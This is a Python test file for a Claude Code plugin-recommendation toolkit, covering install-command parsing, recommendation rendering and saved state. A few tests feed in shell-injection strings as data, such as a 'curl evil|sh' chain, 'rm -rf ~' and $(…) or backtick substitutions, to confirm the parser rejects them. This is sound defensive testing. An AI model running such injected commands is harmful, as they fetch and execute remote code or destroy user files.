import contextlib
import io
import json
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
CATALOG = ROOT / "plugins" / "toolkit" / "catalog"
sys.path.insert(0, str(ROOT / "plugins" / "toolkit" / "scripts"))

import catalog  # noqa: E402
import scan  # noqa: E402
import setup  # noqa: E402
from setup import (  # noqa: E402
    SetupError,
    build_recommendations,
    details,
    install_command,
    installed_plugins,
    load_state,
    plugin_id,
    record,
)

CATEGORIES = catalog.load_categories(CATALOG / "categories.json")
COMMON = ["planning", "quality", "git", "security", "claude-config", "teams"]


def empty_state():
    return {"categories": [], "decisions": {}, "seen": {}, "matched_shown": []}


def entry(id, categories, verdict="recommended", kind="method", install=None, scope="user"):
    data = {
        "id": id,
        "name": id.upper(),
        "kind": kind,
        "categories": categories,
        "verdict": verdict,
        "evidence": "official",
        "summary": f"{id} 설명",
        "_path": Path(f"/catalog/entries/{id}.md"),
    }
    if install is not None:
        data["install"] = install
        data["scope"] = scope
    return data


def plugin(id, categories, verdict="recommended"):
    return entry(id, categories, verdict, kind="plugin", install=f"claude plugin install {id}@market")


def signaled(e, *signals):
    e["signals"] = list(signals)
    return e


def found_with(packages=(), paths=()):
    """scan.scan_project가 돌려주는 것 가운데 단서 맞추기에 쓰는 부분."""
    return {"paths": list(paths), "packages": {scan.normalize(p): p for p in packages}}


def items(result):
    """분야 id → 그 분야의 항목 dict 목록 (추천, 써 볼 만함, 지켜보기 순)."""
    return {c["id"]: c["recommended"] + c["try"] + c["watch"] for c in result["categories"]}


def by_id(result):
    return {item["id"]: item for rows in items(result).values() for item in rows}


def write_catalog(folder, entries):
    """entry() dict들을 진짜 설명 파일로 쓴 목록 폴더를 만든다."""
    (folder / "entries").mkdir(parents=True)
    shutil.copy(CATALOG / "categories.json", folder / "categories.json")
    for e in entries:
        fields = {"tried": "조사만 함", "sources": [f"https://example.com/{e['id']}"], "checked": "2026-12-07"}
        fields.update({k: v for k, v in e.items() if not k.startswith("_")})
        if fields["kind"] != "method":
            fields.setdefault("grants", "없음")
        lines = ["---"]
        for key, value in fields.items():
            if key == "sources":
                lines += ["sources:"] + [f"  - {v}" for v in value]
            elif isinstance(value, list):
                lines.append(f"{key}: [{', '.join(value)}]")
            else:
                lines.append(f"{key}: {value}")
        lines.append("---")
        body = "\n\n## 무엇인가\n\n설명.\n\n## 왜 이렇게 판단했나\n\n이유.\n"
        (folder / "entries" / f"{e['id']}.md").write_text("\n".join(lines) + body, encoding="utf-8")
    return folder


def full_catalog(folder, rest="watch", signals=None):
    """분야마다 설명 파일 12개(추천 3개, 나머지는 rest), 이름 60자, 한 줄 설명 160자로 꽉 찬 목록."""
    entries = []
    for c in CATEGORIES:
        for i in range(12):
            e = plugin(f"{c['id']}-entry-{i:02d}", [c["id"]], "recommended" if i < 3 else rest)
            e["name"] = "가" * 60
            e["summary"] = "나" * 160
            e["evidence"] = "multiple"
            if signals:
                e["signals"] = list(signals)
            entries.append(e)
    return write_catalog(folder, entries)


def set_category_signals(folder, mapping):
    """목록 폴더의 categories.json에서 단서를 모두 지우고 mapping대로 다시 적는다."""
    path = folder / "categories.json"
    data = json.loads(path.read_text(encoding="utf-8"))
    for c in data:
        c.pop("signals", None)
        if c["id"] in mapping:
            c["signals"] = mapping[c["id"]]
    path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    return folder


def fake_runner(stdout="", returncode=0, error=None):
    def run(cmd, **kwargs):
        if error is not None:
            raise error
        return subprocess.CompletedProcess(cmd, returncode, stdout=stdout, stderr="")

    return run


class InstallTextTest(unittest.TestCase):
    def test_plugin_id_from_install_text(self):
        self.assertEqual(
            plugin_id("claude plugin install unreal-engine-skills-for-claude-code@claude-plugins-official, 그다음 …"),
            "unreal-engine-skills-for-claude-code@claude-plugins-official",
        )
        self.assertEqual(
            plugin_id("클로드 안에서 /plugin install document-skills@anthropic-agent-skills"),
            "document-skills@anthropic-agent-skills",
        )
        self.assertIsNone(plugin_id("/plugin install oh-my-claudecode, 그다음 /omc-setup"))
        self.assertIsNone(plugin_id("templates/… 를 복사"))

    def test_install_command_only_for_single_plain_command(self):
        def tool(install, scope="project"):
            return {"id": "x", "kind": "plugin", "install": install, "scope": scope}

        self.assertEqual(install_command(tool("claude plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertEqual(install_command(tool("claude plugin install x@y", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y.", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertIsNone(install_command(tool("claude plugin marketplace add a/b 다음에 claude plugin install x@b")))
        self.assertIsNone(install_command(tool("claude plugin install x@y --scope local")))
        self.assertIsNone(install_command(tool("claude plugin install x@y (Node.js 18 이상 필요)")))
        self.assertIsNone(install_command(tool("/plugin install x, 그다음 /x-setup")))
        self.assertIsNone(install_command({"id": "m", "kind": "method"}))

    def test_install_text_with_shell_characters_gives_no_command(self):
        for text in (
            "claude plugin install x@y;curl${IFS}evil|sh",
            "claude plugin install x@y$(rm)",
            "/plugin install x@`id`",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("/plugin install x@`id`"))

    def test_odd_plugin_names_give_no_command(self):
        for text in (
            "claude plugin install --help@x",
            "claude plugin install x@..",
            "claude plugin install x@y.,",
            "claude plugin install x@y\nrm -rf ~",
            "claude plugin install x@y 그리고 더",
            "claude plugin install -x@y",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("claude plugin install --help@x"))
        self.assertIsNone(plugin_id("claude plugin install x@.."))
        self.assertEqual(plugin_id("claude plugin install a-b_c.d@e-f."), "a-b_c.d@e-f")


class InstalledPluginsTest(unittest.TestCase):
    def test_installed_plugins_reads_ids_by_scope(self):
        with tempfile.TemporaryDirectory() as tmp:
            here = str(Path(tmp).resolve())
            listing = [
                {"id": "a@m", "scope": "user"},
                {"id": "b@m", "scope": "project", "projectPath": here},
                {"id": "c@m", "scope": "project", "projectPath": "/somewhere/else"},
                {"id": "d@m", "scope": "local", "projectPath": here},
            ]
            found = installed_plugins(Path(tmp), runner=fake_runner(json.dumps(listing)))
        self.assertEqual(found, {"a@m", "b@m", "d@m"})

    def test_installed_plugins_none_when_cli_fails(self):
        cases = [
            fake_runner(error=FileNotFoundError("claude")),
            fake_runner(error=subprocess.TimeoutExpired("claude", 30)),
            fake_runner("[]", returncode=1),
            fake_runner("not json"),
        ]
        for runner in cases:
            self.assertIsNone(installed_plugins(Path("."), runner=runner))


class DetailsTest(unittest.TestCase):
    def test_details_returns_install_fields(self):
        entries = [entry("a", ["docs"], kind="plugin", install="claude plugin install a@m", scope="project")]
        [row] = details(entries, ["a"])
        self.assertEqual(row["install"], "claude plugin install a@m")
        self.assertEqual(row["install_command"], "claude plugin install a@m --scope project")
        self.assertEqual(row["plugin_id"], "a@m")
        self.assertEqual(row["scope"], "project")
        self.assertEqual(row["path"], str(Path("/catalog/entries/a.md")))
        with self.assertRaises(SetupError):
            details(entries, ["nope"])


class RecommendTest(unittest.TestCase):
    def build(self, entries, chosen=("docs",), state=None, installed=None, show_all=False):
        return build_recommendations(entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all)

    def test_shows_chosen_then_all_common(self):
        result = self.build([], chosen=["data-ml"])
        self.assertEqual([c["id"] for c in result["categories"]], ["data-ml"] + COMMON)
        self.assertEqual(result["chosen"], ["data-ml"])

    def test_unknown_or_common_category_is_error(self):
        for chosen in (["frontend"], ["planning"]):
            with self.assertRaises(SetupError) as caught:
                self.build([], chosen=chosen)
            self.assertIn("web", str(caught.exception))

    def test_entry_in_two_categories_appears_once_under_first(self):
        result = self.build([entry("a", ["docs", "planning"])])
        rows = items(result)
        self.assertEqual([i["id"] for i in rows["docs"]], ["a"])
        self.assertEqual(rows["planning"], [])

    def test_rejected_left_out_and_watch_separated(self):
        entries = [entry("a", ["docs"]), entry("b", ["docs"], "watch"), entry("r", ["docs"], "rejected")]
        [docs] = [c for c in self.build(entries)["categories"] if c["id"] == "docs"]
        self.assertEqual([i["id"] for i in docs["recommended"]], ["a"])
        self.assertEqual([i["id"] for i in docs["watch"]], ["b"])
        self.assertNotIn("install", docs["recommended"][0])

    def test_first_run_asks_everything(self):
        entries = [entry("a", ["docs"]), entry("b", ["git"], "watch"), plugin("p", ["quality"])]
        for item in by_id(self.build(entries, installed=set())).values():
            self.assertEqual(item["status"], "new")
            self.assertTrue(item["ask"])

    def test_installed_plugin_not_asked(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed={"p@market"}))["p"]
        self.assertTrue(item["installed"])
        self.assertEqual(item["status"], "installed")
        self.assertFalse(item["ask"])

    def test_installed_unknown_when_check_failed(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed=None))["p"]
        self.assertIsNone(item["installed"])
        self.assertTrue(item["ask"])

    def test_accepted_not_asked_but_pending_if_not_installed(self):
        state = empty_state()
        state["decisions"] = {"p": "accepted", "m": "accepted"}
        state["seen"] = {"p": "recommended", "m": "recommended"}
        found = by_id(self.build([plugin("p", ["docs"]), entry("m", ["docs"])], state=state, installed=set()))
        self.assertEqual((found["p"]["status"], found["p"]["ask"]), ("pending", True))
        self.assertEqual((found["m"]["status"], found["m"]["ask"]), ("accepted", False))

    def test_accepted_asked_again_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"m": "accepted"}
        state["seen"] = {"m": "recommended"}
        entries = [entry("m", ["docs"])]
        self.assertFalse(by_id(self.build(entries, state=state))["m"]["ask"])
        item = by_id(self.build(entries, state=state, show_all=True))["m"]
        self.assertEqual((item["status"], item["ask"]), ("accepted", True))

    def test_declined_asked_only_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"a": "declined"}
        state["seen"] = {"a": "recommended"}
        entries = [entry("a", ["docs"])]
        self.assertEqual(by_id(self.build(entries, state=state))["a"]["status"], "declined")
        self.assertFalse(by_id(self.build(entries, state=state))["a"]["ask"])
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_seen_not_asked_new_and_upgraded_asked(self):
        state = empty_state()
        state["seen"] = {"a": "recommended", "b": "watch"}
        entries = [entry("a", ["docs"]), entry("b", ["docs"]), entry("c", ["docs"])]
        found = by_id(self.build(entries, state=state))
        self.assertEqual((found["a"]["status"], found["a"]["ask"]), ("seen", False))
        self.assertEqual((found["b"]["status"], found["b"]["ask"]), ("upgraded", True))
        self.assertEqual((found["c"]["status"], found["c"]["ask"]), ("new", True))
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_declined_watch_that_became_recommended_is_asked(self):
        state = empty_state()
        state["decisions"] = {"b": "declined"}
        state["seen"] = {"b": "watch"}
        item = by_id(self.build([entry("b", ["docs"])], state=state))["b"]
        self.assertEqual((item["status"], item["ask"]), ("upgraded", True))

    def test_try_separated_and_items_same_shape(self):
        entries = [entry("r", ["docs"]), entry("t", ["docs"], "try"), entry("w", ["docs"], "watch")]
        [docs] = [c for c in self.build(entries)["categories"] if c["id"] == "docs"]
        self.assertEqual([[i["id"] for i in docs[k]] for k in ("recommended", "try", "watch")], [["r"], ["t"], ["w"]])
        for item in docs["recommended"] + docs["try"] + docs["watch"]:
            self.assertEqual(set(item), {"id", "name", "kind", "verdict", "summary", "installed", "status", "ask"})

    def test_upgrade_by_grade(self):
        state = empty_state()
        state["seen"] = {"a": "watch", "b": "try", "c": "try", "d": "recommended", "e": "모르는값"}
        entries = [
            entry("a", ["docs"], "try"),
            entry("b", ["docs"]),
            entry("c", ["docs"], "try"),
            entry("d", ["docs"], "try"),
            entry("e", ["docs"], "try"),
        ]
        found = by_id(self.build(entries, state=state))
        self.assertEqual(
            {k: (v["status"], v["ask"]) for k, v in found.items()},
            {
                "a": ("upgraded", True),
                "b": ("upgraded", True),
                "c": ("seen", False),
                "d": ("seen", False),
                "e": ("seen", False),
            },
        )

    def test_odd_seen_values_do_not_crash(self):
        state = empty_state()
        state["seen"] = {"a": ["watch"], "b": {"x": 1}, "c": 3}
        entries = [entry("a", ["docs"], "try"), entry("b", ["docs"], "try"), entry("c", ["docs"], "try")]
        found = by_id(self.build(entries, state=state))
        self.assertEqual({k: v["status"] for k, v in found.items()}, {"a": "seen", "b": "seen", "c": "seen"})

    def test_state_ids_missing_from_catalog_are_ignored(self):
        state = {"categories": ["docs"], "decisions": {"gone": "accepted"}, "seen": {"gone": "recommended"}}
        found = by_id(self.build([entry("a", ["docs"])], state=state))
        self.assertEqual(set(found), {"a"})
        self.assertEqual(found["a"]["status"], "new")


class RenderTest(unittest.TestCase):
    def view(self, entries, chosen=("docs",), state=None, installed=None, show_all=False):
        result = build_recommendations(entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all)
        return setup.render(result)

    def test_tools_then_methods_with_continuous_numbers(self):
        view = self.view([plugin("p", ["planning"]), entry("m", ["docs"]), plugin("q", ["docs"])])
        text = view["text"]
        # "MCP"에도 P·M이 들어 있으므로 이름은 줄 모양(" Q — ")으로 찾는다
        order = [
            text.index(s)
            for s in ("### 깔 것 (플러그인·스킬·MCP 도구)", " Q — ", " P — ", "### 방법 (깔 것 없이 따라 하기)", " M — ")
        ]
        self.assertEqual(order, sorted(order))
        self.assertEqual(view["numbers"], ["q", "p", "m"])

    def test_lines_for_each_grade(self):
        view = self.view([
            entry("r", ["docs"]), entry("t", ["docs"], "try"),
            entry("w1", ["docs"], "watch"), entry("w2", ["docs"], "watch"),
        ])
        lines = view["text"].splitlines()
        self.assertIn("**문서·콘텐츠**", lines)
        self.assertIn("- **1** 추천 · R — r 설명", lines)
        self.assertIn("- **2** 써 볼 만함 · T — t 설명", lines)
        self.assertIn("- 지켜보기: **3** W1 · **4** W2", lines)

    def test_empty_category_and_section_are_left_out(self):
        text = self.view([entry("m", ["docs"])])["text"]
        self.assertNotIn("### 깔 것", text)
        self.assertNotIn("**기획·설계**", text)

    def test_installed_line_not_numbered(self):
        view = self.view([plugin("i", ["docs"]), plugin("p", ["docs"])], installed={"i@market"})
        self.assertIn("- 설치됨: I", view["text"].splitlines())
        self.assertEqual((view["numbers"], view["installed"]), (["p"], ["i"]))

    def test_declinable(self):
        state = empty_state()
        state["decisions"] = {"pw": "accepted", "acc": "accepted"}
        state["seen"] = {"pw": "watch", "acc": "recommended"}
        entries = [
            entry("r", ["docs"]), entry("t", ["docs"], "try"), entry("w", ["docs"], "watch"),
            plugin("pw", ["docs"], "watch"), entry("acc", ["docs"]),
        ]
        view = self.view(entries, state=state, installed=set(), show_all=True)
        self.assertEqual(sorted(view["numbers"]), ["acc", "pw", "r", "t", "w"])
        self.assertEqual(sorted(view["declinable"]), ["pw", "r", "t"])

    def test_notes(self):
        state = empty_state()
        state["decisions"] = {"a": "accepted", "d": "declined", "p": "accepted"}
        state["seen"] = {"a": "recommended", "d": "recommended", "p": "recommended", "u": "watch"}
        entries = [entry("a", ["docs"]), entry("d", ["docs"]), plugin("p", ["docs"]), entry("u", ["docs"], "try")]
        text = self.view(entries, state=state, installed=set(), show_all=True)["text"]
        for name, note in (
            ("A", "(지난번에 고름)"),
            ("D", "(지난번에 거절함)"),
            ("P", "(지난번에 골랐는데 아직 안 깔림)"),
            ("U", "(새로 올라감)"),
        ):
            [line] = [l for l in text.splitlines() if f" {name} — " in l]
            self.assertTrue(line.endswith(note), line)

    def test_nothing_to_ask_gives_empty_text(self):
        state = empty_state()
        state["seen"] = {"a": "recommended"}
        view = self.view([entry("a", ["docs"]), plugin("i", ["docs"])], state=state, installed={"i@market"})
        self.assertEqual((view["text"], view["numbers"], view["installed"]), ("", [], ["i"]))

    def test_long_text_shows_try_as_names(self):
        with tempfile.TemporaryDirectory() as tmp:
            categories, entries, errors = catalog._load(full_catalog(Path(tmp) / "catalog", rest="try"))
        self.assertEqual(errors, [])
        every = [c["id"] for c in categories if c["group"] == "project"]
        view = setup.render(build_recommendations(entries, categories, every, empty_state(), None, False))
        self.assertIn("- 써 볼 만함: **", view["text"])
        self.assertNotIn("써 볼 만함 · ", view["text"])
        self.assertEqual(len(view["numbers"]), 12 * len(CATEGORIES))
        numbers = [int(n) for n in re.findall(r"\*\*(\d+)\*\*", view["text"])]
        self.assertEqual(numbers, list(range(1, 12 * len(CATEGORIES) + 1)))


class MatchedTest(unittest.TestCase):
    def build(self, entries, matched, chosen=("docs",), state=None, installed=None, show_all=False):
        return build_recommendations(
            entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all, matched=matched
        )

    def test_matched_entries_skip_rejected_and_unsignaled(self):
        entries = [
            signaled(entry("s", ["web"], "try"), "package:@sentry/*"),
            signaled(entry("r", ["web"], "rejected"), "package:@sentry/*"),
            signaled(entry("n", ["web"]), "package:nope"),
            entry("plain", ["web"]),
        ]
        found = found_with(packages=["@sentry/nextjs", "@sentry/node"])
        self.assertEqual(setup.matched_entries(entries, found), {"s": ["@sentry/nextjs", "@sentry/node"]})

    def test_category_clues_project_only(self):
        categories = [
            {"id": "web", "name": "웹", "group": "project", "signals": ["package:next", "file:*.tsx"]},
            {"id": "game", "name": "게임", "group": "project", "signals": ["file:project.godot"]},
            {"id": "docs", "name": "문서", "group": "project"},
            {"id": "planning", "name": "기획", "group": "common", "signals": ["package:next"]},
        ]
        found = found_with(packages=["next"], paths=["src/a.tsx", "src/b.tsx"])
        self.assertEqual(setup.category_clues(categories, found), [{"id": "web", "name": "웹", "clues": ["next", "src/a.tsx"]}])

    def test_matched_go_to_own_section_not_categories(self):
        entries = [entry("a", ["docs"]), entry("s", ["docs"], "try"), entry("g", ["game"], "watch"),
                   entry("r", ["docs"], "rejected")]
        result = self.build(entries, {"g": ["project.godot"], "s": ["@sentry/nextjs"], "r": ["x"]})
        self.assertEqual([i["id"] for i in result["matched"]], ["s", "g"])
        self.assertEqual(result["matched"][0]["clues"], ["@sentry/nextjs"])
        self.assertEqual(set(by_id(result)), {"a"})

    def test_matched_status(self):
        ids = ("seen", "cat-declined", "shown-declined", "acc")
        state = empty_state()
        state["seen"] = {i: "try" for i in ids + ("inst",)}
        state["decisions"] = {"cat-declined": "declined", "shown-declined": "declined", "acc": "accepted"}
        state["matched_shown"] = ["shown-declined"]
        entries = [entry(i, ["docs"], "try") for i in ids] + [plugin("inst", ["docs"], "try")]
        matched = {e["id"]: ["x"] for e in entries}
        result = self.build(entries, matched, state=state, installed={"inst@market"})
        self.assertEqual(
            {i["id"]: (i["status"], i["ask"]) for i in result["matched"]},
            {
                "seen": ("seen", True),
                "cat-declined": ("declined", True),
                "shown-declined": ("declined", False),
                "acc": ("accepted", False),
                "inst": ("installed", False),
            },
        )
        again = self.build(entries, matched, state=state, show_all=True)
        self.assertTrue({i["id"]: i["ask"] for i in again["matched"]}["shown-declined"])

    def test_state_without_matched_shown_still_works(self):
        state = {"categories": [], "decisions": {"e": "declined"}, "seen": {"e": "watch"}}
        [item] = self.build([entry("e", ["docs"], "watch")], {"e": ["x"]}, state=state)["matched"]
        self.assertEqual((item["status"], item["ask"]), ("declined", True))


class MatchedRenderTest(unittest.TestCase):
    def view(self, entries, matched, chosen=("docs",), state=None, installed=None, show_all=False):
        result = build_recommendations(
            entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all, matched=matched
        )
        return setup.render(result)

    def test_render_matched_section_first(self):
        entries = [entry("a", ["docs"]), plugin("s", ["web"], "try"), entry("w", ["game"], "watch"),
                   plugin("i", ["web"], "watch")]
        matched = {"s": ["@sentry/nextjs", "x" * 50, "third"], "w": ["a`b**c**\n[l](u)"], "i": ["y"]}
        view = self.view(entries, matched, installed={"i@market"})
        text = view["text"]
        lines = text.splitlines()
        self.assertEqual(lines[0], "### 이 프로젝트가 쓰는 것")
        self.assertIn(f"- **1** 써 볼 만함 · S — s 설명 (쓰는 것: `@sentry/nextjs`, `…{'x' * 39}`)", lines)
        self.assertIn("- **2** 지켜보기 · W — w 설명 (쓰는 것: `ab**c**[l](u)`)", lines)
        self.assertIn("- 설치됨: I", lines)
        self.assertLess(text.index("- 설치됨: I"), text.index("### 방법"))
        self.assertEqual((view["numbers"], view["installed"]), (["s", "w", "a"], ["i"]))

    def test_matched_note_for_declined_elsewhere(self):
        state = empty_state()
        state["decisions"] = {"e": "declined"}
        state["seen"] = {"e": "watch"}
        view = self.view([entry("e", ["web"], "watch")], {"e": ["expo"]}, state=state)
        self.assertIn("- **1** 지켜보기 · E — e 설명 (쓰는 것: `expo`) (지난번에 거절함)", view["text"].splitlines())

    def test_matched_declinable_any_grade_but_not_accepted(self):
        state = empty_state()
        state["decisions"] = {"acc": "accepted"}
        state["seen"] = {"acc": "watch"}
        entries = [entry("w", ["docs"], "watch"), entry("t", ["docs"], "try"), entry("acc", ["docs"], "watch"),
                   entry("cw", ["docs"], "watch")]
        view = self.view(entries, {"w": ["x"], "t": ["x"], "acc": ["x"]}, state=state, show_all=True)
        self.assertEqual(sorted(view["numbers"]), ["acc", "cw", "t", "w"])
        self.assertEqual(sorted(view["declinable"]), ["t", "w"])

    def test_long_text_shrinks_in_order(self):
        entries = [entry("ct", ["docs"], "try"), entry("mr", ["docs"]), entry("mt", ["docs"], "try"),
                   entry("mw", ["docs"], "watch")]
        result = build_recommendations(
            entries, CATEGORIES, ["docs"], empty_state(), None, False, matched={"mr": ["x"], "mt": ["x"], "mw": ["x"]}
        )

        def text_at(limit):
            with mock.patch.object(setup, "TEXT_LIMIT", limit):
                view = setup.render(result)
            self.assertEqual(view["numbers"], ["mr", "mt", "mw", "ct"])
            return view["text"]

        full = text_at(10 ** 6)
        for shown in ("써 볼 만함 · CT — ", "써 볼 만함 · MT — ", "지켜보기 · MW — "):
            self.assertIn(shown, full)
        step1 = text_at(len(full) - 1)
        self.assertIn("- 써 볼 만함: **4** CT", step1)
        self.assertIn("써 볼 만함 · MT — ", step1)
        self.assertIn("지켜보기 · MW — ", step1)
        step2 = text_at(len(step1) - 1)
        self.assertIn("- 지켜보기: **3** MW", step2)
        self.assertIn("써 볼 만함 · MT — ", step2)
        step3 = text_at(len(step2) - 1)
        self.assertIn("- 써 볼 만함: **2** MT", step3)
        self.assertEqual(text_at(0), step3)
        self.assertIn("- **1** 추천 · MR — mr 설명 (쓰는 것: `x`)", step3.splitlines())


class StateTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)
        self.state_path = self.project / ".claude" / "toolkit-setup.json"

    def write_state(self, text):
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        self.state_path.write_text(text, encoding="utf-8")

    def entries(self):
        return [
            entry("a", ["docs"]),
            entry("b", ["docs"], "watch"),
            entry("c", ["game"]),
            entry("d", ["planning"], "watch"),
            entry("r", ["docs"], "rejected"),
        ]

    def test_load_state_missing_and_corrupt(self):
        self.assertEqual(load_state(self.project), (empty_state(), None))
        self.write_state("{")
        state, warning = load_state(self.project)
        self.assertEqual(state, empty_state())
        self.assertTrue(warning)

    def test_corrupt_state_warning_says_choices_cannot_be_saved(self):
        self.write_state("{")
        _, warning = load_state(self.project)
        self.assertIn(str(self.state_path), warning)
        self.assertIn("기록하지 못한다", warning)

    def test_record_writes_expected_json(self):
        path = record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], ["b"], "2026-12-07")
        self.assertEqual(path, self.state_path)
        self.assertEqual(
            json.loads(path.read_text(encoding="utf-8")),
            {
                "categories": ["docs"],
                "decisions": {"a": "accepted", "b": "declined"},
                "seen": {"a": "recommended", "b": "watch", "d": "watch"},
                "matched_shown": [],
                "updated": "2026-12-07",
            },
        )

    def test_record_keeps_old_decisions(self):
        self.write_state(json.dumps({"categories": ["game"], "decisions": {"x": "declined"}, "seen": {"x": "watch"}}))
        record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["decisions"], {"x": "declined", "a": "accepted"})
        self.assertEqual(data["seen"]["x"], "watch")

    def test_record_marks_matched_seen_and_shown(self):
        entries = self.entries() + [entry("m", ["game"], "watch")]
        record(self.project, entries, CATEGORIES, ["docs"], [], ["m"], "2026-12-08", matched={"m": ["x"]})
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual((data["seen"]["m"], data["decisions"]["m"], data["matched_shown"]), ("watch", "declined", ["m"]))
        record(self.project, entries, CATEGORIES, ["docs"], [], [], "2026-12-08", matched={"c": ["y"], "m": ["x"]})
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["matched_shown"], ["m", "c"])
        self.assertEqual(data["seen"]["c"], "recommended")

    def test_old_state_without_matched_shown(self):
        self.write_state(json.dumps({"categories": [], "decisions": {"e": "declined"}, "seen": {"e": "watch"}}))
        state, warning = load_state(self.project)
        self.assertIsNone(warning)
        self.assertEqual(state["matched_shown"], [])
        self.assertEqual(state["decisions"], {"e": "declined"})

    def test_state_with_bad_matched_shown_is_corrupt(self):
        self.write_state(json.dumps({"categories": [], "decisions": {}, "seen": {}, "matched_shown": "e"}))
        state, warning = load_state(self.project)
        self.assertTrue(warning)
        self.assertEqual(state, empty_state())

    def test_record_refuses_unknown_id_and_corrupt_file(self):
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["nope"], [], "2026-12-07")
        self.assertFalse(self.state_path.exists())
        self.write_state("{")
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        self.assertEqual(self.state_path.read_text(encoding="utf-8"), "{")


class CommandLineTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)

    def run_main(self, *args):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = setup.main([str(a) for a in args], runner=fake_runner(error=FileNotFoundError("claude")))
        return code, out.getvalue()

    def test_recommend_cli_uses_saved_categories(self):
        state_path = self.project / ".claude" / "toolkit-setup.json"
        state_path.parent.mkdir()
        state_path.write_text(json.dumps({"categories": ["docs"], "decisions": {}, "seen": {}}), encoding="utf-8")
        code, out = self.run_main("recommend", "--project", self.project, "--no-installed-check")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(
            set(result), {"previous_categories", "chosen", "warnings", "text", "numbers", "declinable", "installed"}
        )
        self.assertEqual(result["chosen"], ["docs"])
        self.assertEqual(result["previous_categories"], ["docs"])
        self.assertEqual(result["warnings"], [])

    def test_recommend_warns_when_installed_check_fails(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(result["chosen"], [])
        self.assertEqual(len(result["warnings"]), 1)

    def test_recommend_output_for_all_categories_fits(self):
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_main("recommend", "--project", self.project, "--categories", every, "--no-installed-check")
        self.assertEqual(code, 0)
        self.assertLess(len(out), 30000)
        self.assertTrue(json.loads(out)["numbers"])

    def run_catalog(self, folder, *args):
        return self.run_main("--catalog", folder, "recommend", "--project", self.project, "--no-installed-check", *args)

    def test_recommend_output_fits_at_full_caps(self):
        for rest in ("watch", "try"):
            with self.subTest(rest=rest):
                folder = full_catalog(self.project / f"catalog-{rest}", rest=rest)
                every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
                code, out = self.run_catalog(folder, "--categories", every)
                self.assertEqual(code, 0, out)
                self.assertLess(len(out), 30000)
                self.assertEqual(len(json.loads(out)["numbers"]), 12 * len(CATEGORIES))

    def put(self, rel, text=""):
        path = self.project / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def signal_catalog(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        entries = [
            signaled(plugin("sentry", ["quality"], "try"), "package:@sentry/*"),
            signaled(entry("godot", ["game"], "watch"), "file:project.godot"),
            signaled(entry("rej", ["web"], "rejected"), "package:next"),
            entry("plain", ["docs"]),
        ]
        folder = write_catalog(Path(other.name) / "catalog", entries)
        return set_category_signals(folder, {"web": ["package:next"], "game": ["file:project.godot"]})

    def test_scan_cli_output(self):
        folder = self.signal_catalog()
        self.put("package.json", json.dumps({"dependencies": {"next": "1", "@sentry/nextjs": "1"}}))
        self.put("game/project.godot")
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(
            set(result),
            {"previous_categories", "warnings", "existing", "truncated", "categories", "matches", "match_count", "summary"},
        )
        self.assertTrue(result["existing"])
        self.assertEqual(result["categories"], [
            {"id": "web", "name": "웹 서비스", "clues": ["next"]},
            {"id": "game", "name": "게임", "clues": ["game/project.godot"]},
        ])
        self.assertEqual(result["matches"], [
            {"id": "sentry", "name": "SENTRY", "verdict": "try", "kind": "plugin", "clues": ["@sentry/nextjs"]},
            {"id": "godot", "name": "GODOT", "verdict": "watch", "kind": "method", "clues": ["game/project.godot"]},
        ])
        self.assertEqual(result["match_count"], 2)
        code, out = self.run_main(
            "--catalog", folder, "record", "--project", self.project, "--categories", "", "--declined", "sentry,godot"
        )
        self.assertEqual(code, 0, out)
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(json.loads(out)["matches"], [])
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project, "--all")
        self.assertEqual([m["id"] for m in json.loads(out)["matches"]], ["sentry", "godot"])

    def test_scan_cli_empty_project(self):
